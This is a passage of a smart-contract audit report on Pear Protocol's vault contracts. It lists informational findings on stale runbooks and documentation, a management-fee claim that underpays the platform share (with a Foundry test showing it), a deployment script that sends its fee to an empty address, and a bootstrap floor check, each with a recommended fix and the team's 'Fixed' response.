4. **Off-chain: keepers settle in id order.** Queued requests now settle first-in, first-out. Only pearAdmin may skip the head of the queue. A batch must list its ids in strictly ascending order. When the head request cannot be paid (a blocked receiver, dust, or more than the cash on hand), pearAdmin force-cancels it. Otherwise every request behind it waits.
```

File: [src/PearVault.sol#L1819-L1830](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/PearVault.sol#L1819-L1830)

```solidity
function _cancelWithdrawal(uint256 withdrawalId) private {
    WithdrawalRequest storage request = withdrawalQueue[withdrawalId];
    if (request.executed) revert AlreadyExecuted();
    // code
    // Mark as executed (cancelled)
    request.executed = true;

    // Return locked shares to the original user
    _transfer(address(this), user, shares);
```

File: [src/PearVault.sol#L923-L928](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/PearVault.sol#L923-L928)

```solidity
uint256 feeTerms = comptroller().filingFeeTerms(address(this), _vaultWithdrawalFeeBPS, super.previewRedeem(shares));
// code
uint256 withdrawalId = nextWithdrawalId++;
```

File: [cast-runner.md#L379-L381](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/cast-runner.md#L379-L381)

```bash
# --- PearAdmin: Batch execute withdrawals ---
cast send $VAULT "batchExecuteWithdrawal(uint256[])" "[0,1,2]" \
  --private-key $ADMIN_KEY --rpc-url $RPC
```

File: [src/PearVault.sol#L1750-L1753](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/PearVault.sol#L1750-L1753)

```solidity
uint256 previousId;
for (uint256 i = 0; i < withdrawalIds.length; i++) {
    uint256 withdrawalId = withdrawalIds[i];
    if (withdrawalId <= previousId) revert InvalidWithdrawal();
```

File: [upgrade-runbook.md#L77](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/upgrade-runbook.md#L77)

```markdown
- The vault links `ManagementFeeAccounting`. Forge deploys the library in the same run, so pass `--verify` to verify it together with the vault.
```

File: [script/SenderScript.sol#L17-L23](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/script/SenderScript.sol#L17-L23)

```solidity
function _requireNoPendingTransactions(address sender) private {
    bytes memory raw = vm.rpc("eth_getTransactionCount", string.concat('["', vm.toString(sender), '","pending"]'));
    require(
        vm.parseUint(vm.toString(raw)) == vm.getNonce(sender),
        "sender has pending transactions: wait for them, or finish the earlier run with --resume"
    );
}
```

File: [management-fee-plan.md#L204](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/management-fee-plan.md#L204)

```markdown
The vault pays the claim from its HyperEVM cash, and most of the money sits on HyperCore. Proposed: a claim pays at most what `_liquidForDirectExit()` allows. That keeps cash already promised to queued withdrawals for them first. Anything left stays owed, and Pear brings money home from HyperCore the same way it does for queued withdrawals.
```

## Impact

Operators who follow these procedures would cancel cash-short exits that would have settled, send a batch command that reverts, follow a library step that makes the upgrade broadcast revert, and expect a bring-home alone to pay a fee claim.

## Recommendation

1. `upgrade-runbook.md:36`: "When the head request cannot be paid for a reason other than cash (a receiver the asset refuses, or a request worth 0), pearAdmin force-cancels it. A head that is only short of cash waits for funds to come home; pearAdmin may settle payable requests behind it out of order."
2. `cast-runner.md:379-381`:

   ```bash
   # --- Batch execute withdrawals (ids strictly ascending, from 1; only pearAdmin may skip the head) ---
   cast send $VAULT "batchExecuteWithdrawal(uint256[])" "[1,2,3]" \
     --private-key $ADMIN_KEY --rpc-url $RPC
   ```

3. `management-fee-plan.md:204`: replace the last sentence with "Anything left stays owed. If money brought home from HyperCore lands in the agent's HyperEVM wallet, move it to the vault and call `claimManagementFee()` again."
4. `upgrade-runbook.md:77`: "Deploy `ManagementFeeAccounting` first, in its own transaction, confirm it has code, and pass its address to every script run with `--libraries src/libraries/ManagementFeeAccounting.sol:ManagementFeeAccounting:<address>`; the scripts then link it and do not deploy it."

## Team Response

Fixed.

# [I-03] `contract-reference.md` and NatSpec Misstate What `totalAssets` and `totalWithdrawn` Count, Who Can Settle, What a Quote Matches and What the Deposit Hold Blocks

## Severity

Informational Risk

## Description

`contract-reference.md` and NatSpec in `PearVault.sol` and `IPearVault.sol` describe NAV, the flow totals, the queue and the deposit hold differently from the code at `8c95a82`.

1. **The `totalAssets()` description omits three legs.** `contract-reference.md:54` sums the EVM reserve "net of `leaderFeesOwed`" and perp value "across dex indices 0…`comptroller.getPerpDexCount()-1`", and says every perp read "must resolve". The code also deducts management fees owed and pending (`src/PearVault.sol:653-654`, `:663-667`), adds listed spot tokens (`src/Comptroller.sol:167`) and adds dex index `count` when that read succeeds (`src/libraries/HyperliquidHelper.sol:198-200`), so a NAV rebuilt from the reference is wrong. PR 37 added all three; the text was not updated.
2. **`totalWithdrawn()` also counts booked management fees.** `contract-reference.md:57` says it "sums the gross value of every exit (payout plus both fees) at settlement", and the NatSpec counts value that "left NAV through an exit" (`src/PearVault.sol:212`) or "through exits" (`src/interfaces/IPearVault.sol:403`). `_accrueManagementFee()` also adds every booked fee (`src/PearVault.sol:1240`), so the total overstates exits. PR 37 added the booking; the texts were not updated.
3. **Anyone may settle only the queue head.** `src/PearVault.sol:1314-1315`: "The reserve cannot be held hostage: anyone may settle a queued request the moment the vault can pay it". Callers other than pearAdmin may settle only the queue head (`src/PearVault.sol:1451-1454`), so no one but pearAdmin can settle the requests behind an unpayable head until it is cancelled or settled; each later holder can still cancel their own request and release its reserve (`src/PearVault.sol:1792-1795`). PR 37 added the head order; the comment was not updated.
4. **A quote can disagree with queued settlement.** `src/PearVault.sol:1684-1686` says `_exitFees()` is shared "so a quote can never disagree with what settlement pays". `previewRedeem()` (through `_worstCaseNet()`, `:1086`, `:1097`) and `previewRedeemFor()` (`:1604`) pass terms 0, the fee in force, while queued settlement passes the terms locked at filing (`:1486`), so, for a request filed after the upgrade, they can differ when the withdrawal fee or minimum fee in force has changed since filing. PR 37 added the locked terms and kept the claim.
5. **The deposit hold also blocks new requests.** `src/PearVault.sol:233` and `:237` say the hold applies "before an instant exit (`redeem()`/`withdraw()`)" and "Queued exits are not held". `requestWithdrawal()` reverts `DirectWithdrawNotAllowed` in the same window (`src/PearVault.sol:910`); only settlement of a request already filed is not held. PR 37 added the hold and extended it to requests without updating this NatSpec. `canDirectWithdraw()` (`src/PearVault.sol:639-641`, `:1327-1329`) checks only liquidity and takes no owner, so during a holder's hold it can answer true while that holder's `redeem()` reverts `DirectWithdrawNotAllowed` (`:1516`); `maxRedeem(owner)` checks the hold (`:1183`).

## Location of Affected Code

File: [contract-reference.md#L54](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/contract-reference.md#L54)

```markdown
- **`totalAssets()`** — sums (all normalized to 6 dp): vault EVM reserve **net of `leaderFeesOwed`** + agent EVM asset balance + agent HyperCore **perp** value across dex indices 0…`comptroller.getPerpDexCount()-1` + agent HyperCore **spot** (asset + token-0/USDC leg) + agent HyperCore **lend-pool** supply value (same two token legs) + in-flight, minus the agent's lend-pool borrow value. Short-circuits to just the EVM reserve when `totalSupply()==0`. Perp reads are gas-capped and every one must resolve: a failed or short read reverts `AccountMarginSummaryFailed`, and an unset (zero) count reverts `PerpDexCountNotSet`. They are accumulated as signed values, so negative perp equity is deducted alongside the lend-pool borrow and only the final NAV is floored at zero; the lend-pool read (`0x0811`) is gas-capped too and counts as zero when it fails, which it does for any account that has never used the pool for that token.
```

File: [src/PearVault.sol#L653-L654](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/PearVault.sol#L653-L654)

```solidity
uint256 nav = _managementFeeBase();
return nav - _pendingManagementFee(nav);
```

File: [src/PearVault.sol#L663-L667](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/PearVault.sol#L663-L667)

```solidity
function _managementFeeBase() private view returns (uint256) {
    uint256 gross = _assetsBeforeManagementFee();
    uint256 owed = _managementFee.leaderOwed + _managementFee.platformOwed;
    return gross > owed ? gross - owed : 0;
}
```

File: [src/Comptroller.sol#L167](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/Comptroller.sol#L167)

```solidity
_listedSpotValue(agent, assetTokenId);
```

File: [src/libraries/HyperliquidHelper.sol#L198-L200](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/libraries/HyperliquidHelper.sol#L198-L200)

```solidity
(bool probed, bytes memory above) = ACCOUNT_MARGIN_SUMMARY_PRECOMPILE_ADDRESS
    .staticcall{ gas: PERP_DEX_PROBE_GAS }(abi.encode(uint32(dexCount), agent));
if (probed && above.length >= 128) total += int256(abi.decode(above, (AccountMarginSummary)).accountValue);
```

File: [contract-reference.md#L57](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/contract-reference.md#L57)

```markdown
- **Flow totals / PnL:** `totalDeposited()` sums every asset unit credited to a depositor (the bootstrap net of the activation fee, plus each `deposit`/`mint`); `totalWithdrawn()` sums the gross value of every exit (payout plus both fees) at settlement, and nothing at `claimLeaderFees`. Both only ever grow. Lifetime PnL = `totalAssets() + totalWithdrawn() − totalDeposited()`. Vaults that were live before the upgrade that added them start at 0 and need the event history before that block added in — see known-issues C-9.
```

File: [src/PearVault.sol#L212](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/PearVault.sol#L212)

```solidity
/// @notice Every asset unit that has left NAV through an exit, summed over the vault's life.
```

File: [src/interfaces/IPearVault.sol#L403](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/interfaces/IPearVault.sol#L403)

```solidity
* @notice Cumulative gross value (payout + fees) that has left NAV through exits.
```

File: [src/PearVault.sol#L1240](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/PearVault.sol#L1240)

```solidity
totalWithdrawn += ManagementFeeAccounting.accrue(_managementFee, comptroller(), _managementFeeBase());
```

File: [src/PearVault.sol#L1312-L1315](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/PearVault.sol#L1312-L1315)

```solidity
/// @dev Gross assets the vault can pay out instantly: the free balance less what the
///      queue is already owed, so cash brought home for queued requests goes to them
///      first. The reserve cannot be held hostage: anyone may settle a queued request
///      the moment the vault can pay it, which pays its owner and releases the reserve.
```

File: [src/PearVault.sol#L1451-L1454](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/PearVault.sol#L1451-L1454)

```solidity
if (!_isPearAdmin()) {
    uint256 head = _withdrawalHead;
    while (head < withdrawalId && (head == 0 || withdrawalQueue[head].executed)) ++head;
    if (head != withdrawalId) revert WithdrawalOutOfOrder();
```

File: [src/PearVault.sol#L1684-L1686](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/PearVault.sol#L1684-L1686)

```solidity
* @dev Single source of the exit fees, shared by `previewRedeem`, `previewRedeemFor`
*      and `_settleWithdrawalFees` so a quote can never disagree with what settlement
*      pays. The clamp lives in `Comptroller.exitFees` to keep this implementation
```

File: [src/PearVault.sol#L1097](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/PearVault.sol#L1097)

```solidity
(uint256 wFee, uint256 pFee) = _exitFees(gross, _feeOnRaw(gross, _performanceFeeBPS), 0);
```

File: [src/PearVault.sol#L1604](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/PearVault.sol#L1604)

```solidity
(uint256 wFee, uint256 pFee) = _exitFees(gross, _quotePerformanceFee(owner, gross, shares), 0);
```

File: [src/PearVault.sol#L1486](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/PearVault.sol#L1486)

```solidity
_settleWithdrawalFees(user, assetsBeforeFee, shares, userTotalShares, request.feeTerms);
```

File: [src/PearVault.sol#L233-L237](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/PearVault.sol#L233-L237)

```solidity
/// @notice Blocks a deposit's receiver waits before an instant exit (`redeem`/`withdraw`).
// code
///      HyperEVM's one-second small blocks. Queued exits are not held.
```

File: [src/PearVault.sol#L910](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/PearVault.sol#L910)

```solidity
if (block.number < lastDepositBlock[msg.sender] + DEPOSIT_HOLD_BLOCKS) revert DirectWithdrawNotAllowed();
```

## Impact

Integrators and maintainers relying on these texts misjudge what NAV and `totalWithdrawn` contain, expect any caller to release the queue reserve and quotes to match queued payouts, and expect a recent depositor to be able to queue; no execution path is affected.

## Recommendation

1. `contract-reference.md:54`: open with "**`totalAssets()`** — gross NAV minus `leaderManagementFeesOwed() + platformManagementFeesOwed()` (floored at 0), minus the management fee pending since `lastFeeAccrual()`." Insert "+ each listed spot token other than the asset that the agent holds at one lot or more" before "+ in-flight", and replace "every one must resolve" with "reads below the count must resolve; the agent's value at index `count` is added when that read resolves." After the perp revert list, add: "Each listed spot token other than the asset is read too: a failed balance read reverts `SpotBalanceFailed`, and a failed or zero price for a token held at one lot or more reverts `SpotPxFailed`."
2. `contract-reference.md:57`: "`totalWithdrawn()` sums the gross value of every exit (payout plus both exit fees) at settlement and every management fee when it is booked, including a fee `claimManagementFee()` books first; paying a fee already booked adds nothing." In `src/PearVault.sol:212` and `src/interfaces/IPearVault.sol:403`, write "left NAV through an exit or a booked management fee", and add to the `@dev` at `src/PearVault.sol:213-214` that each management fee is also counted when it is booked.
3. `src/PearVault.sol:1314-1315`: "Anyone may settle the head request once the vault can pay it; a head that cannot be paid stops non-admin settlement of every request behind it until the head is settled or cancelled, by its holder or by pearAdmin's force-cancel. pearAdmin may settle out of order meanwhile, and each later holder can cancel their own request."
4. `src/PearVault.sol:1685-1686`: "… so `previewRedeemFor()` matches what an instant exit pays, and `previewRedeem()` is a conservative quote. A request filed after the upgrade settles at the terms locked at filing (`feeTerms`), which the quotes do not use."
5. `src/PearVault.sol:233`: "Blocks a deposit's receiver waits before an instant exit (`redeem()`/`withdraw()`) or a new `requestWithdrawal()`." `:237`: "Settlement of a request filed earlier is not held." In the NatSpec of `canDirectWithdraw()` (`src/interfaces/IPearVault.sol:191-195`), state that it checks liquidity only and ignores the deposit hold, which `maxRedeem(owner)` reflects.

## Team Response

Fixed.

# [I-04] `managementFeeClaim` Scales Pear's Share Down by a Leader Share It Will Not Pay

## Severity

Informational Risk

## Description

`Comptroller.managementFeeClaim()` sizes a claim from vault cash after reserves, `amount = min(owed, balance - reserved)`. It then splits `amount` pro rata: `platformFee = amount * platformOwed / owed`, and the leader gets the rest.

When the leader seat is held by the agent or the vault, `leaderFee` stays `0`. When the leader cannot receive the asset, `ManagementFeeAccounting.claim()` sets `leaderFee` to `0` after `trySafeTransfer()` fails. In both cases, `platformFee` is still scaled by `platformOwed / owed`. With free cash equal to `platformOwed`, a claim pays Pear only `platformOwed^2 / owed`, which is 10% at a 1000 bps split. Each further claim pays a fraction of what is left. Once `available * platformOwed < owed`, `Math.mulDiv()` rounds `platformFee` down to `0`.

`management-fee-plan.md:17` makes partial claims proportional, but `management-fee-plan.md:202` also says "Pear's share is paid even when the leader's is not". The pro-rata split breaks that rule whenever the leader's share goes unpaid.

## Location of Affected Code

File: [src/Comptroller.sol#L236-L245](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/Comptroller.sol#L236-L245)

```solidity
uint256 platformOwed = v.platformManagementFeesOwed();
uint256 owed = v.leaderManagementFeesOwed() + platformOwed;
if (owed == 0) return (leader, recipient, 0, 0);
uint256 balance = IERC20(v.asset()).balanceOf(vault);
uint256 reserved = v.leaderFeesOwed() + pendingAssets + (v.activationFeeReserved() ? 1e6 : 0);
uint256 amount = Math.min(owed, balance > reserved ? balance - reserved : 0);
platformFee = Math.mulDiv(amount, platformOwed, owed);
// A leader seat held by the vault or its agent would pay back into NAV, so its share
// stays owed. Pear's share is paid either way.
if (leader != agent && leader != vault) leaderFee = amount - platformFee;
```

File: [src/libraries/ManagementFeeAccounting.sol#L43-L48](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/libraries/ManagementFeeAccounting.sol#L43-L48)

```solidity
state.platformOwed -= platformFee;
if (platformFee != 0) token.safeTransfer(recipient, platformFee);
// A leader who cannot receive the asset (a blacklisted address) keeps their share owed
// and does not block Pear's.
if (leaderFee != 0 && !token.trySafeTransfer(leader, leaderFee)) leaderFee = 0;
state.leaderOwed -= leaderFee;
```

## Impact

When the leader seat is held by the agent or the vault, or the leader is blacklisted, a claim pays Pear only `min(available, owed) * platformOwed / owed`. With free cash equal to its own owed balance, it gets its platform split (10% at 1000 bps) of it, and full payment needs free cash that also covers the unpaid leader share. Once free cash is small, it gets nothing. For example, with `platformOwed` of 183,559,808 units in free cash, Pear is paid 18,355,980, and with 5 units free, it is paid 0 while 165,203,828 stay owed.

## Proof of Concept

The vault accrues 335 days of 200 bps fees (365 days after the rate is set, less the 30-day notice), and the leader hands ownership to the agent. `pearAdmin` then claims with free cash equal to `platformOwed`, and again with 5 units free. The fixture's 6-decimal token stands in for USDC.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

import { VaultFixture, PearVault } from "test/VaultFixture.sol";

contract ManagementFeeClaimScalingTest is VaultFixture {
    function test_ClaimUnderpaysPearWhenLeaderShareIsUnpaid() public {
        vm.prank(owner);
        comptroller.setManagementFeePlatformBps(1000);

        // 1. 335 days of 2% fees (365 days less the 30-day notice); the leader hands
        //    ownership to the agent.
        PearVault a = _feeVault(365 days);
        uint256 platformOwed = a.platformManagementFeesOwed();
        assertEq(a.leaderManagementFeesOwed(), 1_652_038_274);
        assertEq(platformOwed, 183_559_808);
        address agentA = a.agent();
        vm.prank(owner);
        a.transferOwnership(agentA);

        // 2. With free cash equal to platformOwed, Pear is paid 10% of it.
        _keepCash(a, platformOwed);
        uint256 before = token.balanceOf(feeRecipient);
        vm.prank(pearAdmin);
        a.claimManagementFee();
        assertEq(token.balanceOf(feeRecipient) - before, 18_355_980);

        // 3. With 5 units of free cash, Pear is paid nothing though it is still owed.
        _keepCash(a, 5);
        before = token.balanceOf(feeRecipient);
        vm.prank(pearAdmin);
        a.claimManagementFee();
        assertEq(token.balanceOf(feeRecipient) - before, 0);
        assertEq(a.platformManagementFeesOwed(), 165_203_828);
    }

    /// Vault with a 2% management fee, warped `elapsed` past its creation and accrued.
    function _feeVault(uint256 elapsed) internal returns (PearVault v) {
        v = _newVault(0, 0);
        vm.prank(owner);
        comptroller.setManagementFeeRate(address(v), 200);
        vm.warp(block.timestamp + elapsed);
        v.accrueManagementFee();
    }

    /// Moves vault cash out until `free` remains above the reserved activation fee.
    function _keepCash(PearVault v, uint256 free) internal {
        uint256 excess = token.balanceOf(address(v)) - (free + ACTIVATION_FEE);
        vm.prank(address(v));
        assertTrue(token.transfer(address(0xdead), excess));
    }
}
```

Save as `test/audit/ManagementFeeClaimScaling.t.sol` (the test contract inherits `VaultFixture`) and run `forge test --match-path test/audit/ManagementFeeClaimScaling.t.sol -vv`.

## Recommendation

- In `managementFeeClaim()`, skip the pro-rata split when the leader's share will not be paid:

```diff
-        platformFee = Math.mulDiv(amount, platformOwed, owed);
+        platformFee = (leader == agent || leader == vault)
+            ? Math.min(platformOwed, balance > reserved ? balance - reserved : 0)
+            : Math.mulDiv(amount, platformOwed, owed);
```

- In `ManagementFeeAccounting.claim()`, pay Pear the leader's unpaid share when the leader transfer fails, and include it in the emitted `platformFee`:

```diff
-        if (leaderFee != 0 && !token.trySafeTransfer(leader, leaderFee)) leaderFee = 0;
+        if (leaderFee != 0 && !token.trySafeTransfer(leader, leaderFee)) {
+            uint256 extra = Math.min(state.platformOwed, leaderFee);
+            leaderFee = 0;
+            state.platformOwed -= extra;
+            platformFee += extra;
+            if (extra != 0) token.safeTransfer(recipient, extra);
+        }
```

- The library change needs a new vault implementation and a beacon upgrade. Note in `management-fee-plan.md` that a claim with an unpaid leader share is not split pro rata.

## Team Response

Fixed.

# [I-05] `CreateVault.s.sol` Sends the Bootstrap Fee in HYPE to an Address With No Code

## Severity

Informational Risk

## Description

`CreateVault.s.sol` reads the new vault's address with `getVault(getVaultCount() - 1)` while forge simulates the script, then uses it for the agent's and the owner's `approve()` and for `loadFirstDeposit{value: bootstrapFee}`. Forge broadcasts the calls exactly as recorded in the simulation.

The factory's CREATE2 salt includes `block.timestamp`, so the broadcast `createVault()` deploys the vault at a different address. The three later calls go to an address with no code: the approvals do nothing and `loadFirstDeposit()` becomes a plain HYPE transfer. No vault can ever be deployed at that address, since its salt holds a past timestamp.

## Location of Affected Code

File: [script/CreateVault.s.sol#L59-L61](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/script/CreateVault.s.sol#L59-L61)

```solidity
// Get the actual vault address from factory (return value unreliable due to deterministic deploy with block.timestamp)
uint256 vaultCount = PearVaultFactory(factoryAddress).getVaultCount();
address vault = PearVaultFactory(factoryAddress).getVault(vaultCount - 1);
```

File: [script/CreateVault.s.sol#L77-L81](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/script/CreateVault.s.sol#L77-L81)

```solidity
uint256 bootstrapFee = comptroller.getCreationDepositFee() + comptroller.getAgentGasFee();

vm.startBroadcast(deployer);
assetToken.approve(vault, firstDepositAmount);
PearVault(vault).loadFirstDeposit{value: bootstrapFee}(firstDepositAmount);
```

File: [src/PearVaultFactory.sol#L263-L266](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/PearVaultFactory.sol#L263-L266)

```solidity
vaultAddress = LibClone.deployDeterministicERC1967BeaconProxy(
    address(_beacon),
    keccak256(abi.encodePacked(owner_, agent, name_, block.timestamp, _allVaults.length))
);
```

## Impact

The operator loses `getCreationDepositFee() + getAgentGasFee()` in HYPE, and the real vault is left without its first deposit and without the agent's approval.

## Recommendation

Stop `CreateVault.s.sol` after `createVault()`, and fund the vault in a second run that takes `VAULT_ADDRESS`, as `DepositToVault.s.sol` already does.

## Team Response

Fixed.

# [I-06] `loadFirstDeposit`'s Floor Check Ignores `SEED_SHARES`, so a Bootstrap at the Documented Floor Panics When `minimumDeposit` Is Below `1e6`

## Severity

Informational Risk

## Description

`loadFirstDeposit()` mints `SEED_SHARES` (`1e6`) to `0xdead` and gives the leader `amount - HYPERCORE_ACTIVATION_FEE - SEED_SHARES` shares, so it needs `amount >= 2e6`. The floor check only requires `amount >= minimumDeposit + HYPERCORE_ACTIVATION_FEE`.

`setMinimumDeposit()` accepts values below `1e6` (from `10,000` at the default minimum fee). With such a minimum:

- an amount from `minimumDeposit + 1e6` up to `2e6 - 1` passes the check and then reverts with `Panic(0x11)`; through `createVaultWithDeposit()`, the whole creation reverts;
- an amount of exactly `2e6` succeeds, and the leader gets 0 shares. This also holds at a minimum of exactly `1e6`.

The factory NatSpec and `contract-reference.md:22` state the same wrong floor.

## Location of Affected Code

File: [src/PearVault.sol#L552-L566](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/PearVault.sol#L552-L566)

```solidity
if (amount < comptroller().getMinimumDeposit() + HYPERCORE_ACTIVATION_FEE) {
    revert InvalidAmount();
}
// code
uint256 creditedAmount = amount - HYPERCORE_ACTIVATION_FEE;
// 1:1 at zero supply, so the leader's shares and assets are the same number.
uint256 shares = previewDeposit(creditedAmount) - SEED_SHARES;
_mint(SEED_SHARES_HOLDER, SEED_SHARES);
_mint(vaultOwner_, shares);
```

File: [src/Comptroller.sol#L606-L612](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/Comptroller.sol#L606-L612)

```solidity
function setMinimumDeposit(uint256 newAmount) external override onlyOwner {
    require(newAmount > 0, "Minimum deposit must be positive");
    // A scheduled raise of the floor passed this cap when it was set; hold it to the cap too.
    require(
        Math.max(getMinFeeAmount(), minFeeRaise.amount) <= (newAmount * MAX_MIN_FEE_BPS) / BASIS_POINTS,
        "Minimum deposit below 10x min fee"
    );
```

File: [src/PearVaultFactory.sol#L144-L145](https://github.com/pear-protocol/pear-vault-smartcontracts/blob/8c95a82e9a2ab0b41fbf4499c1277f9194aa76dc/src/PearVaultFactory.sol#L144-L145)

```solidity
* @param depositAmount First-deposit amount, in asset units. Must clear
*        `minimumDeposit + HYPERCORE_ACTIVATION_FEE` or the vault will reject it.
```

## Impact

With an owner-set `minimumDeposit` below `1e6`, a bootstrap at the documented floor panics. With one at or below `1e6`, a bootstrap of exactly `2e6` gives the leader no shares. The default `10e6` is not affected.

## Recommendation

Check the real floor in `loadFirstDeposit()`, and state it in the factory NatSpec and `contract-reference.md:22`:

```diff
-  if (amount < comptroller().getMinimumDeposit() + HYPERCORE_ACTIVATION_FEE) {
+  if (amount < Math.max(comptroller().getMinimumDeposit(), SEED_SHARES + 1) + HYPERCORE_ACTIVATION_FEE) {
     revert InvalidAmount();
   }
```

## Team Response

Fixed.
